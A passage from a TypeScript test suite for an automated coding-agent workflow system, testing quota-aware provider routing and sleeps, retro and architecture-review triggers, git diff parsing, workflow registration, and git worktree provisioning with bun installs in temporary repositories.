    assert.equal(oneKnown.primary.instanceId, "antigravity");
    assert.equal(oneKnown.fallback?.instanceId, "claudeAgent");
  });

  it("extracts blocking window reset times and schedules quota sleeps across 5-hour resets", () => {
    const nowMs = Date.parse("2026-12-13T12:00:00Z");
    const fiveHourReset = nowMs + 12 * 60_000;
    const weeklyReset = nowMs + 3 * 86_400_000;

    // Only the 5-hour window is >= 90%, so resetAtMs tracks the 5-hour reset (not the 3-day weekly reset).
    const fiveHourExhausted = JSON.stringify({
      generatedAt: nowMs - 5_000,
      providers: [
        {
          id: "anthropic",
          auth: "ok",
          accounts: [
            {
              id: "acct-1",
              windows: [
                { id: "five_hour", scoped: false, usedPercent: 95, resetAt: fiveHourReset },
                { id: "seven_day", scoped: false, usedPercent: 40, resetAt: weeklyReset },
              ],
            },
          ],
        },
      ],
    });
    const parsed5h = parseAiUsageSnapshot(fiveHourExhausted, nowMs, "anthropic")!;
    assert.equal(parsed5h.status, "exhausted");
    assert.equal(parsed5h.resetAtMs, fiveHourReset);

    // When both 5-hour and weekly are >= 90%, account remains blocked until BOTH reset (max).
    // Across multiple accounts, capacity returns as soon as the earliest account resets (min).
    const multiAccount = JSON.stringify({
      generatedAt: nowMs - 5_000,
      providers: [
        {
          id: "anthropic",
          auth: "ok",
          accounts: [
            {
              id: "acct-1",
              windows: [
                { id: "five_hour", scoped: false, usedPercent: 95, resetAt: fiveHourReset },
                { id: "seven_day", scoped: false, usedPercent: 93, resetAt: weeklyReset },
              ],
            },
            {
              id: "acct-2",
              windows: [
                {
                  id: "five_hour",
                  scoped: false,
                  usedPercent: 92,
                  resetAt: Math.floor((nowMs + 45 * 60_000) / 1000), // epoch seconds
                },
                { id: "seven_day", scoped: false, usedPercent: 30, resetAt: weeklyReset },
              ],
            },
          ],
        },
      ],
    });
    const parsedMulti = parseAiUsageSnapshot(multiAccount, nowMs, "anthropic")!;
    assert.equal(parsedMulti.status, "exhausted");
    assert.equal(parsedMulti.resetAtMs, nowMs + 45 * 60_000);

    // Antigravity agy usage --json extracts reset_time and ignores disabled / expired buckets.
    const agyExhausted = JSON.stringify({
      status: "SUCCESS",
      command: {
        name: "usage",
        data: {
          groups: [
            {
              displayName: "Gemini Models",
              buckets: [
                {
                  id: "gemini-5h",
                  remaining_fraction: 0.05,
                  reset_time: new Date(nowMs + 20 * 60_000).toISOString(),
                },
                {
                  id: "gemini-weekly",
                  remaining_fraction: 0.6,
                  reset_time: new Date(weeklyReset).toISOString(),
                },
                {
                  id: "disabled-bucket",
                  disabled: true,
                  remaining_fraction: 0,
                  reset_time: new Date(weeklyReset).toISOString(),
                },
              ],
            },
          ],
        },
      },
    });
    const agyParsed = parseAgyUsageJson(agyExhausted, nowMs);
    assert.equal(agyParsed.status, "exhausted");
    assert.equal(agyParsed.usedPercent, 95);
    assert.equal(agyParsed.resetAtMs, nowMs + 20 * 60_000);

    // Wait interval policy: exact reset + 60s buffer when <= 30m, 30m cap <= 6h, 60m cap > 6h, 15m unknown.
    assert.equal(computeQuotaWaitMs(nowMs + 12 * 60_000, nowMs), 13 * 60_000);
    assert.equal(formatSleepDuration(13 * 60_000), "13 minutes");
    assert.equal(computeQuotaWaitMs(nowMs + 2 * 60 * 60_000, nowMs), 30 * 60_000);
    assert.equal(computeQuotaWaitMs(nowMs + 12 * 60 * 60_000, nowMs), 60 * 60_000);
    assert.equal(formatSleepDuration(60 * 60_000), "1 hour");
    assert.equal(computeQuotaWaitMs(null, nowMs), 15 * 60_000);

    // evaluateRouteAvailability returns a wait decision when exhausted (picks earliest provider reset).
    const agyClaudeExhausted: ProviderUsageReading = {
      providerKey: "antigravity-claude",
      status: "exhausted",
      usedPercent: 100,
      resetAtMs: weeklyReset,
      source: "test",
    };
    const waiting = evaluateRouteAvailability(
      "strong",
      [parsed5h, agyParsed, agyClaudeExhausted],
      "seed-1",
      nowMs,
    );
    assert.equal(waiting.primary, null);
    assert.equal(waiting.waitMs, 13 * 60_000);
    assert.equal(waiting.resetAt, new Date(fiveHourReset).toISOString());

    // When NO provider is exhausted (all require re-auth), throws immediately so human sees auth failure.
    assert.throws(
      () =>
        evaluateRouteAvailability(
          "strong",
          [
            { providerKey: "anthropic", status: "reauth_required", usedPercent: null, source: "test" },
            { providerKey: "antigravity", status: "reauth_required", usedPercent: null, source: "test" },
            {
              providerKey: "antigravity-claude",
              status: "reauth_required",
              usedPercent: null,
              source: "test",
            },
          ],
          "seed-1",
          nowMs,
        ),
      /require attention/,
    );

    assert.equal(isQuotaOrRateLimitError("API Error: 429 rate limit exceeded"), true);
    assert.equal(isQuotaOrRateLimitError("You've hit your 5-hour usage limit"), true);
    assert.equal(isQuotaOrRateLimitError("SyntaxError: unexpected token"), false);
  });

  it("durably sleeps on quota exhaustion and retries mid-turn rate limits without pausing", () => {
    const schemaStub = createWorkflowSchemaStub();
    const g = globalThis as Record<string, unknown>;
    const previous = { T3: g.T3, Effect: g.Effect, Schema: g.Schema };
    const runSyncGen = runSyncEffect;

    g.Schema = schemaStub;
    g.Effect = {
      gen: (fn: () => Generator<unknown, unknown, unknown>) => ({
        [Symbol.iterator]: () => fn(),
      }),
      tryPromise: () => ({}),
      fail: (err: unknown) => {
        throw err;
      },
    };

    try {
      // Scenario 1: exhausted on check 1 -> sleeps -> recovers on check 2 -> runs agent once.
      const events: string[] = [];
      const claimed = new Set<string>();
      const claimName = (name: string) => {
        assert.equal(claimed.has(name), false, `duplicate step name: ${name}`);
        claimed.add(name);
      };
      let routeCalls = 0;
      g.T3 = {
        step: (name: string) => {
          claimName(name);
          events.push(`step:${name}`);
          routeCalls++;
          const value =
            routeCalls === 1
              ? { primary: null, fallback: null, readings: [], waitMs: 13 * 60_000 }
              : {
                  primary: { instanceId: "claudeAgent", model: "claude-opus-5-5" },
                  fallback: null,
                  readings: [],
                };
          return {
            [Symbol.iterator]: function* () {
              return value;
            },
          };
        },
        sleep: (name: string, duration: string) => {
          claimName(name);
          events.push(`sleep:${name}:${duration}`);
          return {
            [Symbol.iterator]: function* () {
              return undefined;
            },
          };
        },
        agent: {
          try: (name: string) => {
            claimName(name);
            events.push(`agent:${name}`);
            return {
              [Symbol.iterator]: function* () {
                return { outcome: "done", value: "ok", thread: { threadId: "t1" } };
              },
            };
          },
        },
      };

      const res = runSyncGen(
        runAgentWithFallback({
          name: "implement-agent",
          tier: "strong",
          seed: "openfit#1",
          brief: "test",
          returns: schemaStub.String as unknown as T3WorkflowTypes.SchemaCodec<string>,
        }),
      );
      assert.equal(res.outcome, "done");
      assert.deepEqual(events, [
        "step:implement-agent-route",
        "sleep:implement-agent-quota-wait-1:13 minutes",
        "step:implement-agent-route-2",
        "agent:implement-agent",
      ]);

      // Scenario 2: mid-turn rate limit with no fallback -> cools down & retries with unique names.
      const retryEvents: string[] = [];
      const retryClaimed = new Set<string>();
      let agentCalls = 0;
      g.T3 = {
        step: (name: string) => {
          assert.equal(retryClaimed.has(name), false, `duplicate step name: ${name}`);
          retryClaimed.add(name);
          retryEvents.push(`step:${name}`);
          return {
            [Symbol.iterator]: function* () {
              return {
                primary: { instanceId: "claudeAgent", model: "claude-opus-5-5" },
                fallback: null,
                readings: [],
              };
            },
          };
        },
        sleep: (name: string, duration: string) => {
          assert.equal(retryClaimed.has(name), false, `duplicate step name: ${name}`);
          retryClaimed.add(name);
          retryEvents.push(`sleep:${name}:${duration}`);
          return {
            [Symbol.iterator]: function* () {
              return undefined;
            },
          };
        },
        agent: {
          try: (name: string) => {
            assert.equal(retryClaimed.has(name), false, `duplicate step name: ${name}`);
            retryClaimed.add(name);
            retryEvents.push(`agent:${name}`);
            agentCalls++;
            const outcome =
              agentCalls === 1
                ? { outcome: "failed", reason: "Hit your 5-hour usage limit" }
                : { outcome: "done", value: "ok", thread: { threadId: "t2" } };
            return {
              [Symbol.iterator]: function* () {
                return outcome;
              },
            };
          },
        },
      };

      const retryRes = runSyncGen(
        runAgentWithFallback({
          name: "review-1",
          tier: "strong",
          seed: "openfit#2",
          brief: "test",
          returns: schemaStub.String as unknown as T3WorkflowTypes.SchemaCodec<string>,
        }),
      );
      assert.equal(retryRes.outcome, "done");
      assert.deepEqual(retryEvents, [
        "step:review-1-route",
        "agent:review-1",
        "step:review-1-retry-1-route",
        "sleep:review-1-retry-1-quota-wait-1:15 minutes",
        "step:review-1-retry-1-route-2",
        "agent:review-1-retry-1",
      ]);

      // Scenario 3: non-quota agent failure returns immediately without sleeping or retrying.
      const nonQuotaEvents: string[] = [];
      g.T3 = {
        step: (name: string) => {
          nonQuotaEvents.push(`step:${name}`);
          return {
            [Symbol.iterator]: function* () {
              return {
                primary: { instanceId: "claudeAgent", model: "claude-opus-5-5" },
                fallback: null,
                readings: [],
              };
            },
          };
        },
        sleep: (name: string, duration: string) => {
          nonQuotaEvents.push(`sleep:${name}:${duration}`);
          return {
            [Symbol.iterator]: function* () {
              return undefined;
            },
          };
        },
        agent: {
          try: (name: string) => {
            nonQuotaEvents.push(`agent:${name}`);
            return {
              [Symbol.iterator]: function* () {
                return { outcome: "failed", reason: "TypeScript compilation failed" };
              },
            };
          },
        },
      };

      const nonQuotaRes = runSyncGen(
        runAgentWithFallback({
          name: "triage-agent",
          tier: "standard",
          seed: "openfit#3",
          brief: "test",
          returns: schemaStub.String as unknown as T3WorkflowTypes.SchemaCodec<string>,
        }),
      );
      assert.equal(nonQuotaRes.outcome, "failed");
      assert.deepEqual(nonQuotaEvents, ["step:triage-agent-route", "agent:triage-agent"]);
    } finally {
      Object.assign(g, previous);
    }
  });
});

describe("t3 workflows retro cadence & cooldowns", () => {
  it("triggers retro at >= 10 completed PR lifecycles or >= 7 days with >= 1 note", () => {
    const now = Date.parse("2026-12-13T08:41:00Z");
    const makeNotes = (
      count: number,
      stage: "triage" | "implement" | "review" | "pr",
      createdAt = "2026-12-12T00:00:00Z",
    ) => Array.from({ length: count }, () => ({ stage, createdAt }));

    assert.equal(isRetroDue([], "2026-12-01T00:00:00Z", now), false);
    // 10 implement/review notes before PR lifecycle finishes do NOT trigger early retro.
    assert.equal(isRetroDue(makeNotes(10, "implement"), "2026-12-10T00:00:00Z", now), false);
    assert.equal(isRetroDue(makeNotes(10, "review"), "2026-12-10T00:00:00Z", now), false);
    // 10 completed PR lifecycles DO trigger immediately.
    assert.equal(isRetroDue(makeNotes(10, "pr"), "2026-12-13T00:00:00Z", now), true);
    // 1 note after >= 7 days since last retro triggers weekly retro.
    assert.equal(isRetroDue(makeNotes(1, "review"), "2026-12-05T00:00:00Z", now), true);
    // Fresh repo with no watermark waits 7 days from oldest note (doesn't fire on first run).
    assert.equal(isRetroDue(makeNotes(1, "pr", "2026-12-12T00:00:00Z"), null, now), false);
    assert.equal(isRetroDue(makeNotes(1, "pr", "2026-12-05T00:00:00Z"), null, now), true);

    // Burst batching: 30 PR lifecycles slice into sequential batches of 12 + 12 + 6.
    const burst = Array.from({ length: 30 }, (_, i) => ({
      key: `run-notes/openbudget/${String(i).padStart(3, "0")}`,
      value: { stage: "pr" as const, createdAt: "2026-12-13T08:00:00Z" },
    }));
    const first = sliceRetroBatch(burst, 12);
    assert.equal(first.batch.length, 12);
    assert.equal(first.remaining.length, 18);
    assert.equal(isRetroDue(first.remaining.map((r) => r.value), "2026-12-13T08:41:00Z", now), true);
    const second = sliceRetroBatch(first.remaining, 12);
    assert.equal(second.batch.length, 12);
    assert.equal(second.remaining.length, 6);
    assert.equal(isRetroDue(second.remaining.map((r) => r.value), "2026-12-13T08:41:00Z", now), false);
  });

  it("enforces 30-day dismissal cooldown and normalizes fingerprints", () => {
    const now = Date.parse("2026-12-13T08:41:00Z");
    assert.equal(isDismissedActive("2026-12-01T00:00:00Z", now), true);
    assert.equal(isDismissedActive("2026-11-01T00:00:00Z", now), false);
    assert.equal(findingFingerprint("Flaky Playwright Timeout!"), "flaky-playwright-timeout");
  });
});

describe("t3 workflows arch-review change signals & serialization", () => {
  it("filters product source files and parses git numstat while excluding Renovate and recorded SHAs", () => {
    assert.equal(isProductSourceFile("src/orders/intake.ts"), true);
    assert.equal(isProductSourceFile("apps/web/components/BudgetChart.tsx"), true);
    assert.equal(isProductSourceFile("src/orders/intake.test.ts"), false);
    assert.equal(isProductSourceFile("src/__tests__/intake.ts"), false);
    assert.equal(isProductSourceFile("docs/adr/0001-auth.md"), false);
    assert.equal(isProductSourceFile("bun.lock"), false);
    assert.equal(isProductSourceFile(".github/workflows/ci.yml"), false);
    assert.equal(isProductSourceFile("vite.config.ts"), false);
    assert.equal(isProductSourceFile("src/types/env.d.ts"), false);
    assert.equal(normalizeGitNumstatPath("src/orders/{old.ts => new.ts}"), "src/orders/new.ts");
    assert.equal(normalizeGitNumstatPath("src/a.ts => src/b.ts"), "src/b.ts");

    const numstat = [
      "__COMMIT__aaa111\tsoodoh\tfeat: add order intake",
      "120\t10\tsrc/orders/intake.ts",
      "80\t5\tsrc/orders/intake.test.ts",
      "200\t0\tREADME.md",
      "__COMMIT__bbb222\trenovate[bot]\tchore(deps): bump drizzle",
      "500\t500\tsrc/db/client.ts",
      "__COMMIT__ccc333\tsoodoh\trefactor: deepen billing module",
      "450\t300\tsrc/billing/invoice.ts",
      "__COMMIT__ddd444\tsoodoh\tfeat: split pricing",
      "90\t20\tsrc/orders/{legacy.ts => pricing.ts}",
    ].join("\n");

    const added = [
      "__COMMIT__aaa111",
      "src/orders/intake.ts",
      "src/orders/intake.test.ts",
      "__COMMIT__ccc333",
      "src/billing/invoice.ts",
    ].join("\n");

    // Exclude ccc333 (e.g. a previous arch-review PR merge commit) so it cannot self-trigger.
    const stats = parseProductGitDiff(numstat, added, ["ccc333"]);
    assert.deepEqual(stats.changedFiles, ["src/orders/intake.ts", "src/orders/pricing.ts"]);
    assert.deepEqual(stats.addedFiles, ["src/orders/intake.ts"]);
    assert.equal(stats.changedLines, 130 + 110);
    assert.equal(stats.productCommitCount, 2);
    assert.equal(stats.topHotspots[0]?.file, "src/orders/intake.ts");
    assert.equal(stats.topHotspots[0]?.added, true);
  });

  it("evaluates temporally agnostic arch-review readiness and change bars", () => {
    const makeDiff = (changedCount: number, addedCount: number, changedLines: number) => ({
      changedFiles: Array.from({ length: changedCount }, (_, i) => `src/m${i}/index.ts`),
      addedFiles: Array.from({ length: addedCount }, (_, i) => `src/m${i}/index.ts`),
      changedLines,
      productCommitCount: Math.max(1, changedCount),
      topHotspots: [],
      recentSubjects: [],
    });

    // Idle repo or small spec does not fire.
    assert.equal(
      evaluateArchReviewDue({
        diff: makeDiff(0, 0, 0),
        completedSpecCount: 0,
        openArchIssueCount: 0,
        hasActiveWork: false,
      }).due,
      false,
    );
    assert.equal(
      evaluateArchReviewDue({
        diff: makeDiff(3, 1, 90),
        completedSpecCount: 1,
        openArchIssueCount: 0,
        hasActiveWork: false,
      }).due,
      false,
    );

    // Substantial completed spec fires immediately when repo is quiet and backlog is clear.
    const specDue = evaluateArchReviewDue({
      diff: makeDiff(7, 2, 420),
      completedSpecCount: 1,
      openArchIssueCount: 0,
      hasActiveWork: false,
    });
    assert.equal(specDue.due, true);
    assert.match(specDue.reason, /^completed-spec/);

    // Accumulated product churn fires even without a parent spec.
    const churnDue = evaluateArchReviewDue({
      diff: makeDiff(13, 2, 750),
      completedSpecCount: 0,
      openArchIssueCount: 0,
      hasActiveWork: false,
    });
    assert.equal(churnDue.due, true);
    assert.match(churnDue.reason, /^product-churn/);

    // New-module burst fires even when fewer total files changed.
    const burstDue = evaluateArchReviewDue({
      diff: makeDiff(5, 5, 450),
      completedSpecCount: 0,
      openArchIssueCount: 0,
      hasActiveWork: false,
    });
    assert.equal(burstDue.due, true);
    assert.match(burstDue.reason, /^new-module-burst/);

    // Open arch-review issues or active repo work block scanning.
    assert.equal(
      evaluateArchReviewDue({
        diff: makeDiff(15, 6, 900),
        completedSpecCount: 1,
        openArchIssueCount: 1,
        hasActiveWork: false,
      }).due,
      false,
    );
    assert.equal(
      evaluateArchReviewDue({
        diff: makeDiff(15, 6, 900),
        completedSpecCount: 1,
        openArchIssueCount: 0,
        hasActiveWork: true,
      }).due,
      false,
    );
  });

  it("serializes overlapping module refactors and round-trips arch-review file metadata", () => {
    const blockers = computeFileOverlapBlockers([
      { draftId: "A1", files: ["src/orders/intake.ts"], blockedBy: [] },
      { draftId: "A2", files: ["src/billing/invoice.ts"], blockedBy: [] },
      { draftId: "A3", files: ["src/orders/pricing.ts"], blockedBy: ["A3", "A99"] },
    ]);
    // A2 is in a disjoint module directory -> runs in parallel with A1.
    // A3 shares `src/orders` with A1 -> serialized behind A1 (self/unknown deps ignored).
    assert.deepEqual(blockers, [[], [], ["A1"]]);

    const body = `## Problem\nShallow module.\n\n${formatArchReviewFilesMetadata(["src/orders/intake.ts", "./src/orders/pricing.ts"])}`;
    const extracted = extractFilesFromIssueBody(body);
    assert.deepEqual(extracted, ["src/orders/intake.ts", "src/orders/pricing.ts"]);
    assert.equal(hasHighFileOverlap(["src/orders/intake.ts"], extracted), true);
    assert.equal(hasHighFileOverlap(["src/billing/invoice.ts"], extracted), false);

    const now = Date.parse("2026-12-13T09:11:00Z");
    assert.equal(isArchDismissedActive("2026-11-01T00:00:00Z", now), true);
    assert.equal(isArchDismissedActive("2026-09-01T00:00:00Z", now), false);
  });
});

describe("t3 workflow loader contract", () => {
  it("loads agent-workflows.ts under Node type-stripping and registers all 9 unique workflows", async () => {
    const registered: Array<{
      readonly name: string;
      readonly version: number;
      readonly triggers: unknown[];
      readonly resumeAfter: ReadonlyArray<string>;
    }> = [];

    const schemaStub = createWorkflowSchemaStub();
    const g = globalThis as Record<string, unknown>;
    const previous = {
      T3: g.T3,
      Effect: g.Effect,
      Schema: g.Schema,
      Option: g.Option,
      Duration: g.Duration,
      Schedule: g.Schedule,
    };

    g.Schema = schemaStub;
    g.Effect = { fn: (fn: unknown) => fn, gen: (fn: unknown) => fn };
    g.Option = { isNone: () => true, isSome: () => false };
    g.Duration = {};
    g.Schedule = { exponential: (x: string) => ({ exponential: x }) };
    g.T3 = {
      Tick: { kind: "Tick" },
      workflow: (
        name: string,
        options: { version: number; triggers?: unknown[]; resumeAfter?: ReadonlyArray<string> },
        body: unknown,
      ) => {
        const def = {
          name,
          version: options.version,
          triggers: options.triggers ?? [],
          resumeAfter: options.resumeAfter ?? [],
          asks: {},
          body,
        };
        registered.push(def);
        return def;
      },
      step: Object.assign(() => ({}), { try: () => ({}) }),
      agent: Object.assign(() => ({}), { try: () => ({}) }),
      ask: () => ({}),
      wait: () => ({}),
      sleep: () => ({}),
      invoke: () => ({}),
      within: () => ({}),
      title: () => ({}),
      tags: () => ({}),
      subject: () => ({}),
      stop: () => ({}),
      skip: () => ({}),
      start: () => ({}),
      runs: () => ({}),
      cancel: () => ({}),
      signal: () => ({}),
      signalAll: () => ({}),
      store: { entry: () => ({}), entries: () => ({}), transaction: () => ({}) },
      every: (interval: string) => ({ kind: "every", interval }),
      daily: (time: string) => ({ kind: "daily", time }),
      webhook: (name: string) => ({ kind: "webhook", name }),
      issues: {},
      pullRequests: {},
    };

    try {
      const mod = await import(`./workflows/agent-workflows.ts?test=${Date.now()}`);
      assert.ok(Array.isArray(mod.default), "agent-workflows.ts must default-export workflow array");
      assert.equal(registered.length, 9);
      assert.equal(mod.default.length, 9);

      const names = registered.map((w) => w.name).sort();
      assert.deepEqual(names, [
        "arch-review",
        "dispatcher",
        "implement",
        "pr-lifecycle",
        "retro",
        "smoke",
        "sweep",
        "to-tickets",
        "triage",
      ]);

      // Verify unique (name, version) pairs and expected triggers.
      const keys = new Set(registered.map((w) => `${w.name}@${w.version}`));
      assert.equal(keys.size, 9);
      assert.equal(registered.find((w) => w.name === "dispatcher")?.triggers.length, 1);
      assert.equal(registered.find((w) => w.name === "sweep")?.triggers.length, 1);
      assert.equal(registered.find((w) => w.name === "retro")?.triggers.length, 1);
      assert.equal(registered.find((w) => w.name === "arch-review")?.triggers.length, 1);

      // Durable workflows must configure resumeAfter beyond a 5-hour quota window (> 300 minutes).
      const durationMinutes = (text: string): number => {
        const match = /^(\d+)\s+(minute|minutes|hour|hours)$/.exec(text);
        assert.ok(match, `unexpected resumeAfter duration: ${text}`);
        const value = Number(match[1]);
        return match[2].startsWith("hour") ? value * 60 : value;
      };
      for (const wfName of [
        "triage",
        "to-tickets",
        "implement",
        "pr-lifecycle",
        "sweep",
        "retro",
        "arch-review",
      ]) {
        const wf = registered.find((w) => w.name === wfName);
        assert.ok(wf, `expected workflow ${wfName}`);
        const totalMinutes = wf.resumeAfter.reduce((sum, entry) => sum + durationMinutes(entry), 0);
        assert.ok(
          totalMinutes > 300,
          `expected ${wfName} resumeAfter (${totalMinutes}m) to exceed a 5-hour window`,
        );
      }
    } finally {
      Object.assign(g, previous);
    }
  });
});

describe("t3 workflows writable worktree provisioning", () => {
  async function withTempGitFixture(
    repoName: string,
    fn: (ctx: {
      readonly tmpRoot: string;
      readonly originDir: string;
      readonly seedDir: string;
      readonly projectDir: string;
      readonly t3HomeDir: string;
      readonly worktreesRootDir: string;
      readonly runQuiet: (cmd: string, args: string[], cwd?: string) => string;
    }) => Promise<void>,
  ): Promise<void> {
    const fs = await import("node:fs");
    const os = await import("node:os");
    const path = await import("node:path");
    const { execFileSync } = await import("node:child_process");

    const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), "t3-worktree-test-"));
    try {
      const originDir = path.join(tmpRoot, "origin.git");
      const seedDir = path.join(tmpRoot, "seed");
      const projectDir = path.join(tmpRoot, repoName);
      const t3HomeDir = path.join(tmpRoot, "t3home");
      const worktreesRootDir = path.join(t3HomeDir, "worktrees");

      const runQuiet = (cmd: string, args: string[], cwd?: string) =>
        execFileSync(cmd, args, { cwd, stdio: "pipe", encoding: "utf8" });

      runQuiet("git", ["init", "--bare", "--initial-branch=main", originDir]);
      runQuiet("git", ["clone", originDir, seedDir]);
      runQuiet("git", ["-C", seedDir, "config", "user.name", "Test"]);
      runQuiet("git", ["-C", seedDir, "config", "user.email", "test@example.com"]);

      await fn({
        tmpRoot,
        originDir,
        seedDir,
        projectDir,
        t3HomeDir,
        worktreesRootDir,
        runQuiet,
      });
    } finally {
      fs.rmSync(tmpRoot, { recursive: true, force: true });
    }
  }

  async function writeOfflineBunWorkspaceFixture(
    dir: string,
    runQuiet: (cmd: string, args: string[], cwd?: string) => string,
  ): Promise<void> {
    const fs = await import("node:fs");
    const path = await import("node:path");

    fs.mkdirSync(path.join(dir, "packages", "core"), { recursive: true });
    fs.writeFileSync(path.join(dir, ".gitignore"), "node_modules/\n");
    fs.writeFileSync(
      path.join(dir, "package.json"),
      JSON.stringify(
        {
          name: "fixture-monorepo",
          private: true,
          workspaces: ["packages/*"],
          dependencies: { "@fixture/core": "workspace:*" },
        },
        null,
        2,
      ),
    );
    fs.writeFileSync(
      path.join(dir, "packages", "core", "package.json"),
      JSON.stringify({ name: "@fixture/core", version: "1.0.0", main: "index.js" }, null, 2),
    );
    fs.writeFileSync(
      path.join(dir, "packages", "core", "index.js"),
      "export const ready = true;\n",
    );
    runQuiet("bun", ["install", "--lockfile-only"], dir);
  }

  it("provisions a canonical worktree and runs bun install --frozen-lockfile when bun.lock exists", async () => {
    const fs = await import("node:fs");
    const path = await import("node:path");

    await withTempGitFixture("openbudget", async ({
      tmpRoot,
      originDir,
      seedDir,
      projectDir,
      t3HomeDir,
      worktreesRootDir,
      runQuiet,
    }) => {
      await writeOfflineBunWorkspaceFixture(seedDir, runQuiet);
      runQuiet("git", ["-C", seedDir, "add", "."]);
      runQuiet("git", ["-C", seedDir, "commit", "-m", "feat: initial workspace"]);
      runQuiet("git", ["-C", seedDir, "push", "-u", "origin", "main"]);
      const expectedSha = runQuiet("git", ["-C", seedDir, "rev-parse", "HEAD"]).trim();

      runQuiet("git", ["clone", "--single-branch", "--branch", "main", originDir, projectDir]);
      assert.equal(fs.existsSync(path.join(projectDir, "node_modules")), false);

      // Route T3CODE_HOME through a symlink to verify canonical realpath resolution (e.g. macOS /var -> /private/var).
      fs.mkdirSync(t3HomeDir, { recursive: true });
      const symlinkedT3Home = path.join(tmpRoot, "t3home-link");
      fs.symlinkSync(t3HomeDir, symlinkedT3Home);

      const provisioned = await provisionWritableWorktreeAsync({
        projectPath: projectDir,
        stage: "implement",
        baseBranch: "main",
        branchSlug: "issue-455-Stop mutating bun.lock",
        env: { T3CODE_HOME: symlinkedT3Home },
      });

      assert.equal(provisioned.bunInstalled, true);
      assert.equal(provisioned.baseCommit, expectedSha);
      assert.equal(provisioned.worktreePath, fs.realpathSync.native(provisioned.worktreePath));
      assert.match(provisioned.branch, /^t3\/issue-455-stop-mutating-bun-lock-[0-9a-f]{6}$/);
      assert.equal(provisioned.branch.endsWith(".lock"), false);

      // Must match T3's 2-segment managed worktrees layout: <worktreesRoot>/<repoName>/t3-<token>.
      const rel = path.relative(fs.realpathSync.native(worktreesRootDir), provisioned.worktreePath);
      const segments = rel.split(path.sep);
      assert.equal(segments.length, 2);
      assert.equal(segments[0], "openbudget");
      assert.match(segments[1] ?? "", /^t3-[0-9a-f]{8}-[0-9a-f]{16}$/);

      const checkedOutBranch = runQuiet(
        "git",
        ["-C", provisioned.worktreePath, "branch", "--show-current"],
      ).trim();
      assert.equal(checkedOutBranch, provisioned.branch);

      assert.equal(
        fs.existsSync(
          path.join(provisioned.worktreePath, "node_modules", "@fixture", "core", "index.js"),
        ),
        true,
      );
      assert.equal(
        runQuiet("git", ["-C", provisioned.worktreePath, "status", "--porcelain"]).trim(),
        "",
      );

      await removeWritableWorktreeAsync(projectDir, provisioned, { T3CODE_HOME: symlinkedT3Home });
      assert.equal(fs.existsSync(provisioned.worktreePath), false);
      assert.equal(
        runQuiet("git", ["-C", projectDir, "branch", "--list"]).includes(provisioned.branch),
        false,
      );
    });
  });

  it("skips bun install without bun.lock, rolls back failed implement installs, and lets fix worktrees proceed on drifted PR lockfiles", async () => {
    const fs = await import("node:fs");
    const path = await import("node:path");

    await withTempGitFixture("repo", async ({
      tmpRoot,
      originDir,
      seedDir,
      projectDir,
      t3HomeDir,
      worktreesRootDir,
      runQuiet,
    }) => {
      // 1. main branch has NO bun.lock -> bun install skipped cleanly.
      fs.writeFileSync(path.join(seedDir, "README.md"), "# Non-Bun repo\n");
      runQuiet("git", ["-C", seedDir, "add", "."]);
      runQuiet("git", ["-C", seedDir, "commit", "-m", "docs: readme only"]);
      runQuiet("git", ["-C", seedDir, "push", "-u", "origin", "main"]);

      // Clone project as single-branch on main (before any PR branches exist on origin).
      runQuiet("git", ["clone", "--single-branch", "--branch", "main", originDir, projectDir]);

      const noLock = await provisionWritableWorktreeAsync({
        projectPath: projectDir,
        stage: "implement",
        baseBranch: "origin/main",
        branchSlug: "issue-10-docs",
        env: { T3CODE_HOME: t3HomeDir },
      });
      assert.equal(noLock.bunInstalled, false);
      assert.equal(fs.existsSync(path.join(noLock.worktreePath, "node_modules")), false);

      // 2. Push a valid Bun PR branch to origin (never fetched into single-branch projectDir yet).
      runQuiet("git", ["-C", seedDir, "checkout", "-b", "t3/valid-pr"]);
      await writeOfflineBunWorkspaceFixture(seedDir, runQuiet);
      runQuiet("git", ["-C", seedDir, "add", "."]);
      runQuiet("git", ["-C", seedDir, "commit", "-m", "feat: valid bun pr"]);
      runQuiet("git", ["-C", seedDir, "push", "-u", "origin", "t3/valid-pr"]);
      const validPrSha = runQuiet("git", ["-C", seedDir, "rev-parse", "HEAD"]).trim();

      const fixValid = await provisionWritableWorktreeAsync({
        projectPath: projectDir,
        stage: "fix",
        baseBranch: "t3/valid-pr",
        branchSlug: "pr-41-ci-1",
        env: { T3CODE_HOME: t3HomeDir },
      });
      assert.equal(fixValid.baseCommit, validPrSha);
      assert.equal(fixValid.bunInstalled, true);
      assert.equal(
        fs.existsSync(path.join(fixValid.worktreePath, "node_modules", "@fixture", "core", "index.js")),
        true,
      );

      // 3. Push a branch with a drifted bun.lock:
      // - implement fails AND rolls back worktree + branch.
      // - fix proceeds cleanly with bunInstalled: false so fix-ci can repair bun.lock.
      // - fix STILL fails if bun itself fails to launch (e.g. shim exit 127).
      runQuiet("git", ["-C", seedDir, "checkout", "-b", "t3/broken-lock-pr"]);
      fs.writeFileSync(
        path.join(seedDir, "package.json"),
        JSON.stringify(
          {
            name: "fixture-monorepo",
            private: true,
            workspaces: ["packages/*"],
            dependencies: { "@fixture/core": "workspace:*", "@fixture/missing": "workspace:*" },
          },
          null,
          2,
        ),
      );
      runQuiet("git", ["-C", seedDir, "add", "package.json"]);
      runQuiet("git", ["-C", seedDir, "commit", "-m", "chore: drifted lockfile"]);
      runQuiet("git", ["-C", seedDir, "push", "-u", "origin", "t3/broken-lock-pr"]);
      const brokenSha = runQuiet("git", ["-C", seedDir, "rev-parse", "HEAD"]).trim();

      const beforeBranches = runQuiet("git", ["-C", projectDir, "branch", "--list"]).trim();
      await assert.rejects(
        () =>
          provisionWritableWorktreeAsync({
            projectPath: projectDir,
            stage: "implement",
            baseBranch: "t3/broken-lock-pr",
            branchSlug: "issue-11-broken-lock",
            env: { T3CODE_HOME: t3HomeDir },
          }),
        /bun install --frozen-lockfile failed/,
      );
      assert.equal(runQuiet("git", ["-C", projectDir, "branch", "--list"]).trim(), beforeBranches);
      assert.equal(fs.readdirSync(path.join(worktreesRootDir, "repo")).length, 2);

      const fixBroken = await provisionWritableWorktreeAsync({
        projectPath: projectDir,
        stage: "fix",
        baseBranch: "t3/broken-lock-pr",
        branchSlug: "pr-42-ci-1",
        env: { T3CODE_HOME: t3HomeDir },
      });
      assert.equal(fixBroken.baseCommit, brokenSha);
      assert.equal(fixBroken.bunInstalled, false);
      assert.equal(fs.existsSync(fixBroken.worktreePath), true);
      assert.equal(fs.existsSync(path.join(fixBroken.worktreePath, "node_modules")), false);

